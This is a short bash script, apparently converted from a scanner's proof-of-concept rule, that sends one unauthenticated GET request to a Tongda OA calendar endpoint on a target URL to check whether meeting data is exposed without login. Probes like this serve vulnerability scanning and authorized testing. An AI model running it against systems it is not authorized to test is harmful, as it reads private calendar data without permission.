#!/bin/bash
# Converted from pocs\tongda-meeting-unauthorized-access.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/general/calendar/arrange/get_cal_list.php?starttime=1548058874&endtime=33165447106&view=agendaDay" "Accept-Encoding:deflate" "User-Agent:Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36"
